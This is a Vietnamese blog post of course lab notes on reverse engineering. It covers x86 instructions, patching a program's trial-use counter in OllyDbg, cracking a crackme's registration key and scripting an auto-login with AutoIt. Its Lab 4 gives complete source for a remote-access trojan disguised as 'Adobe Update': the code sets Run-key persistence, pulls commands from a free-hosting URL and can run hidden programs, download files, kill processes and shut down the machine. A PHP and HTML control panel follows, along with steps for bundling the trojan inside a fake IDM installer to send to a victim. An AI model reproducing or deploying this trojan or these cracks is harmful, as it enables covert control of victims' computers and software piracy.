---
title: "REVERSE ENGINEERRING"
date: 2020-06-18
categories: 
  - "ceh"
coverImage: "image-220.png"
---

1. **Gioi Thieu:**

X86:

Regiter:

- **Base**: **EAX, EBX, ECX, EDX, ESI, EDI, EBP, ESP**
- **Instruction**: EIP thanh ghi quan trong nhat, chay con tro
- **Flags**: thanh ghi cờ
- Nhom lenh cpu
- **Gan gia tri:**

**MOV, LEA**

1. **Toan hoc :**

**ADD, SUB, DIV, MUL, INC, DES**

VD: **MOV EAX, 2**

        **ADD EAX, 1**

- **BITS**:

**XOR, OR, NOT, AND**

**XOR EAX, EAX~ MOV EAX, 0**

- **SO SANH:**

**CMP, TEST**

**CMP EAX, 2**

- **NHAY**:

**JMP, JZ/JE, JNZ/JNE, JB**

- **GOI HAM:**

**CALL (=PUSH EIP + JMP)**

- **STACK:**

**PUSH, POP**

**TOOLS: IDA x64BDG, ollybdg, win32disasembler, ....    (giai thuat dich nguoc)**

**LAB1**: Edit crackpdf.com

            **1\. Download + install: crackpdf.com**

            **2. Module 6\\-Inclass-\\Reverse Engineering\\**

                        **ollydbg.zip -> Desktop**

            **3. Open OllyDBG, open: crackpdf.exe**

**3.1 Right-Click (1)/ Search for/All reference text string**

**3.2 Move top: Search for text: your have -> double click**

**3.3 Edit: 32->64**

**3.4 Right-click/ Copy to excutable/ All modification/Copy all/**

            **Close-> Yes: crackpdf2.exe**

Thuc hanh lab: B1

![](images/image-209.png)

![](images/image-210.png)

**Net --> net --> install --> finish**

![](images/image-211.png)

![](images/image-212.png)

Thuc Hanh: B2 cai tool be khoa.**E:\\- Reverse Engineering -\\ollydbg110**

![](images/image-213.png)

Chung ta keo tha vao ollybdg110. Khi ta mo cracker len se co thong bao con han 49 lan du tren co so do ta se tien hanh tim thong tin tren va crack pham mem:

![](images/image-214.png)

![](images/image-215.png)

![](images/image-216.png)

![](images/image-217.png)

![](images/image-218.png)

![](images/image-219.png)

![](images/image-220.png)

![](images/image-221.png)

![](images/image-222.png)

![](images/image-223.png)

![](images/image-224.png)

![](images/image-225.png)

![](images/image-226.png)

![](images/image-227.png)

Nhu vay chung ta da thanh cong viec sua lai gia tri so lan su dung, tuy bien chung thay cai nao thich hop.

LAB 2: Registry pham mem crackme1. **E:\\- Reverse Engineering -\\Crackme.**

![](images/image-228.png)

Sau khi dang ky thong tin bi sai phan mem crackme ko chay lan thu hai nua, ng lap trinh da cau hinh nhu vay, chung ta can biet dc crackme luu gia tri dang ky thong tin o dau, ta dung phan mem ProcessMonitor de kiem tra.

**E:\\06. Malware Threats\\- InClass - \\- Sandbox -\\ProcessMonitor**

![](images/image-229.png)

Ta tien hanh registry be khoa de dang ky . ta chay lai crack me lay thong tin de xin ra ngau nhien de lay ma xor key1 va key 2

![](images/image-230.png)

![](images/image-231.png)

![](images/image-232.png)

![](images/image-233.png)

Chung ta tim xor giua **key 1** vs **key 2**

![](images/image-234.png)

![](images/image-235.png)

![](images/image-236.png)

![](images/image-237.png)

Ta se dat ky lai ten nhu cu va key sau khi **xor**.

![](images/image-238.png)

![](images/image-239.png)

Sau khi dang ky thanh cong ta mo tat mo lai neu thanh cong se ko co thong bao nua

![](images/image-240.png)

![](images/image-241.png)

LAB 3: Tao tool dang nhap tu dong:

**Chuan bi: E:\\Others\\AutoIT**

![](images/image-242.png)

![](images/image-243.png)

Viet tool dang nhap tu dong trang **zing.vn** va diem danh nhat nghe.

![](images/image-244.png)

![](images/image-245.png)

**run("C:\\Program Files\\Mozilla Firefox\\firefox.exe")**  

**sleep("3000")**

**Send("!d")**

**Sleep(1000)**

**Send("http://login.me.zing.vn{enter}")**

**Sleep(1000)**

**send(" username{tab}")**

**Send(" pass{enter}")**

![](images/image-246.png)

![](images/image-247.png)

Sau khi code va test thanh cong chung ta phai doi doi .au3 va icon di. Vi may tinh phai chay file .exe, o day chung ta cai pham mem len  moi doc duoc.

**E:\\06. Malware Threats\\- InClass -\\iconsext.exe**

![](images/image-248.png)

Nhu vay chung ta da code dang nhap tu dong dc. Can nghien cuu code them

![](images/image-249.png)

![](images/image-250.png)

![](images/image-251.png)

Ta se doi .auto login zing thanh auto login zing.exe

![](images/image-252.png)

![](images/image-253.png)

Nhu vay bay h chung ta lay file qua may khac thu nhe.

![](images/image-254.png)

LAB 4: TAO TROJAN:

- **Chuan bi: hostting,**
- **E:\\Others\\AutoIT**
- **Dang ky host free**
- [**https://www.000webhost.com**](https://www.000webhost.com)
- [**nguoibian281.000webhostapp.com**](https://nguoibian281.000webhostapp.com/)

**thuc hanh lam lab:**

**Sau khi ta dang ky hostting thanh cong , ta mo autoIT ta ra file de up len hostting .**

![](images/image-255.png)

![](images/image-256.png)

**File 1 :chung ta dat ten la adobe va co duoi la au3 “adobe.au3”. day la file trojan de gui cho victim.**

**#include <inet.au3>**

**#NoTrayIcon**

**$txt = "http://nguoibian281.000webhostapp.com/lenh.txt"**

**$old = ""**

**InetGet("http://nguoibian281.000webhostapp.com/adobe.au3", @WindowsDir & "\\aupdate.exe")**

**Sleep(20000)**

**RegWrite("HKEY\_LOCAL\_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "Adobe Update", "REG\_SZ", @WindowsDir & "\\aupdate.exe")**

**While (1)**

                **$new = \_inetgetsource($txt)**

                **If $new <> $old Then**

                                **$cmd = StringSplit($new, " ")**

                                **Switch $cmd\[1\]**

                                                **Case "1"**

                                                                **Run($cmd\[2\])**

                                                **Case "1+"**

                                                                **Run($cmd\[2\], "", @SW\_HIDE)**

                                                **Case "2"**

                                                                **InetGet($cmd\[2\], $cmd\[3\], 0, 1)**

                                                **Case "3"**

                                                                **Run("TASKKILL /F /IM " & $cmd\[2\] & ".exe", "", @SW\_HIDE)**

                                                **Case "4"**

                                                                **Run("shutdown -t0")**

                                **EndSwitch**

                                **$old = $new**

                **EndIf**

                **Sleep(5000)**

**WEnd**

![](images/image-257.png)

![](images/image-258.png)

Sau khi code chung save as lai va Convert sau “**adobe.exe**”

![](images/image-259.png)

Tiep theo tao ra 3 file de xu ly lenh.

**File 2 : dat ten “xulilenh.php”**

**<?php**

**$lenh=$\_POST\['lenh'\];**

**$f=fopen("lenh.txt","w");**

**fwrite($f,"$lenh");**

**fclose($f);**

**?>**

**<script>**

**location.href="http://nguoibian281.000webhostapp.com/lenh.htm";**

**</script>**

![](images/image-260.png)

**File 3: dat ten file “lenh.htm” (file nay de thuc thi lenh tren trinh duyet)**

**<form action=xulilenh.php method=POST>**

**<input name=lenh>**

**<input type=submit value=Send>**

**</form>**

![](images/image-261.png)

**File 4: file nay dat ten la “lenh.txt” file nay de trong va cho quyen write tren hosting**.

![](images/image-262.png)

![](images/image-263.png)

Cuoi cung ta upload tat ca cac file len hosting. Va gui file”**adobe.exe**”cho victim, khi victim chay file do hacker gui tren may hacker vao trinh duyet :

![](images/image-264.png)

![](images/image-265.png)

**LAB: huong dan dong goi file “adobe.exe” vao 1 file setup khac “idm.exe”**

![](images/image-266.png)

![](images/image-267.png)

![](images/image-268.png)

![](images/image-269.png)

![](images/image-270.png)

![](images/image-271.png)

![](images/image-272.png)

**Chung ta can tao giong icon IDM**

**E:\\06. Malware Threats\\- InClass -\\iconsext.zip**

![](images/image-273.png)

![](images/image-274.png)

![](images/image-275.png)

![](images/image-276.png)

**Sau khi tao xong icon ta quay lai winrar.**

![](images/image-277.png)

![](images/image-278.png)

![](images/image-279.png)

![](images/image-280.png)

![](images/image-281.png)

Nhu vay ta da dinh kem file “adobe.exe” vao file IDM.exe . ta chay va kiem tra lai

![](images/image-282.png)

![](images/image-283.png)

E:\\06. Malware Threats\\- InClass - \\- Sandbox -\\process monitor

![](images/image-284.png)

![](images/image-285.png)

![](images/image-286.png)

![](images/image-287.png)

![](images/image-288.png)

![](images/image-289.png)

![](images/image-290.png)

Ta kiem ta file co nhiem virus.

![](images/image-291.png)

![](images/image-292.png)

Nhu vay ta thay mot so phan mem dat biet la BitDefender phat hien ra co trojan.
